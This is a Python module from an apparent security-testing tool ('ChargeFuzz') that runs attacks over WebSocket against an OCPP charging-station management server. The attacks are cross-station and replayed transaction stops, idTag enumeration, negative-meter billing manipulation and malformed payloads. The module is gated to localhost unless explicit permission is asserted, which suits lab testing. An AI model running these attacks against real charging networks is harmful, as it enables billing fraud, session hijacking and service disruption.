"""Run the attack suite over a real WebSocket against a CSMS URL.

Localhost-only by default (enforced by transport.assert_local_url before
any network activity). ``allow_remote=True`` is the explicit opt-in the CLI
only sets behind ``--i-have-written-permission``.

Hardened against garbage servers: every attack is isolated, so a server
that sends random bytes, disconnects mid-call, or never replies yields a
complete results list with per-attack error details instead of a crash or
a hang. The only failure that raises is the *initial* connection (there is
nothing to attack), as ``transport.ConnectError``.
"""
import asyncio
import logging

from .transport import (
    ChargeFuzzError,
    ConnectionClosedError,
    OCPPClient,
    assert_local_url,
)

logger = logging.getLogger("chargefuzz.ws_attacks")

BOOT = {"chargePointVendor": "ChargeFuzz", "chargePointModel": "Lab-1"}


def _accepted(resp):
    return isinstance(resp, list) and len(resp) >= 1 and resp[0] == 3


def _status(resp):
    try:
        payload = resp[2]
        if not isinstance(payload, dict):
            return None
        return payload.get("status") or payload.get("idTagInfo", {}).get("status")
    except Exception:
        return None


def _tx_id(resp):
    if _accepted(resp) and len(resp) > 2 and isinstance(resp[2], dict):
        return resp[2].get("transactionId")
    return None


async def _run(url, allow_remote=False, timeout=5.0, retries=2):
    assert_local_url(url, allow_remote=allow_remote)
    results = []

    def record(attack, succeeded, detail):
        results.append({"attack": attack, "succeeded": bool(succeeded),
                        "detail": str(detail)})
        logger.info("attack %-24s %s (%s)", attack,
                    "SUCCEEDED" if succeeded else "blocked", str(detail)[:120])

    async def connect(sid):
        return await OCPPClient.connect(url, sid, timeout=timeout,
                                        retries=retries,
                                        allow_remote=allow_remote)

    # Initial connections: failure here raises (CLI exit 2) — no target.
    a = await connect("STATION-A")
    try:
        b = await connect("STATION-B")
    except BaseException:
        await a.close()
        raise

    async def ensure(client):
        """Reconnect a dead client in place; return error string or None."""
        if not client.closed:
            return None
        try:
            await client.reconnect()
            return None
        except (ChargeFuzzError, OSError) as exc:
            logger.warning("reconnect of %s failed: %s", client.station_id, exc)
            return f"{type(exc).__name__}: {exc}"

    async def call(client, action, payload):
        """(response, error): never raises for transport-level failures."""
        err = await ensure(client)
        if err:
            return None, f"reconnect failed: {err}"
        try:
            return await client.call(action, payload, timeout=timeout), None
        except (ChargeFuzzError, OSError) as exc:
            logger.warning("%s %s failed: %s: %s", client.station_id, action,
                           type(exc).__name__, exc)
            return None, f"{type(exc).__name__}: {exc}"

    try:
        # --- setup + cross-station stop ---------------------------------
        _, boot_err = await call(a, "BootNotification", BOOT)
        r, start_err = await call(a, "StartTransaction", {
            "connectorId": 1, "idTag": "TAG-A", "meterStart": 0,
            "timestamp": "2026-12-22T00:00:00Z"})
        tx = _tx_id(r)
        if tx is None:
            record("cross_station_stop", False,
                   f"setup failed (boot_err={boot_err} start_err={start_err} "
                   f"start_resp={r})")
        else:
            await call(b, "BootNotification", BOOT)
            r2, err = await call(b, "StopTransaction", {
                "transactionId": tx, "meterStop": 100,
                "timestamp": "2026-12-22T01:00:00Z"})
            record("cross_station_stop", _accepted(r2),
                   f"tx={tx} stop_resp={r2} err={err}")

        # --- replay stop -------------------------------------------------
        if tx is None:
            record("replay_stop", False, "no transaction from setup")
        else:
            await call(a, "StopTransaction", {
                "transactionId": tx, "meterStop": 100,
                "timestamp": "2026-12-22T01:02:00Z"})
            r3, err = await call(a, "StopTransaction", {
                "transactionId": tx, "meterStop": 100,
                "timestamp": "2026-12-22T01:05:00Z"})
            record("replay_stop", _accepted(r3), f"resp={r3} err={err}")

        # --- idTag enumeration (bail on first transport error: a silent
        # server would otherwise cost 20 timeouts) -----------------------
        hits, enum_err, tried = 0, None, 0
        for i in range(1, 21):
            rr, enum_err = await call(a, "Authorize", {"idTag": f"TAG-{i:04d}"})
            tried += 1
            if enum_err:
                break
            if _accepted(rr) and _status(rr) == "Accepted":
                hits += 1
        record("idtag_enumeration", hits > 0,
               f"{hits}/{tried} guessed tags Accepted"
               + (f" (stopped: {enum_err})" if enum_err else ""))

        # --- billing manipulation ---------------------------------------
        r, start_err = await call(a, "StartTransaction", {
            "connectorId": 2, "idTag": "TAG-A", "meterStart": 1000,
            "timestamp": "2026-12-22T02:00:00Z"})
        tx2 = _tx_id(r)
        if tx2 is None:
            record("billing_manipulation", False,
                   f"setup failed (start_err={start_err} start_resp={r})")
        else:
            r4, err = await call(a, "StopTransaction", {
                "transactionId": tx2, "meterStop": -5000,
                "timestamp": "2026-12-22T03:00:00Z"})
            record("billing_manipulation", _accepted(r4),
                   f"meterStop=-5000 resp={r4} err={err}")

        # --- out-of-order stop ------------------------------------------
        r5, err = await call(a, "StopTransaction", {
            "transactionId": 424242, "meterStop": 10,
            "timestamp": "2026-12-22T03:00:00Z"})
        record("out_of_order_stop", _accepted(r5), f"resp={r5} err={err}")

        # --- malformed payload: a dead connection here is itself a
        # finding (one bad message must not kill the session); a mere
        # timeout is not. ---------------------------------------------
        err = await ensure(a)
        if err:
            record("malformed_payload", False, f"reconnect failed: {err}")
        else:
            try:
                r6 = await a.call("StopTransaction", {
                    "transactionId": {"bad": "dict"}, "meterStop": 10,
                    "timestamp": "2026-12-22T03:00:00Z"}, timeout=timeout)
                record("malformed_payload", _accepted(r6), f"resp={r6}")
            except ConnectionClosedError as exc:
                record("malformed_payload", True,
                       f"connection died: {type(exc).__name__}: {exc}")
            except (ChargeFuzzError, OSError) as exc:
                record("malformed_payload", False,
                       f"{type(exc).__name__}: {exc}")
    finally:
        await a.close()
        await b.close()
    return results


def run_ws_attacks(url, allow_remote=False, timeout=5.0, retries=2):
    """Synchronous entry point. Raises PermissionGateError for a refused
    non-local URL (before connecting) and ConnectError if the target
    cannot be reached at all; otherwise returns per-attack results."""
    return asyncio.run(_run(url, allow_remote=allow_remote,
                            timeout=timeout, retries=retries))
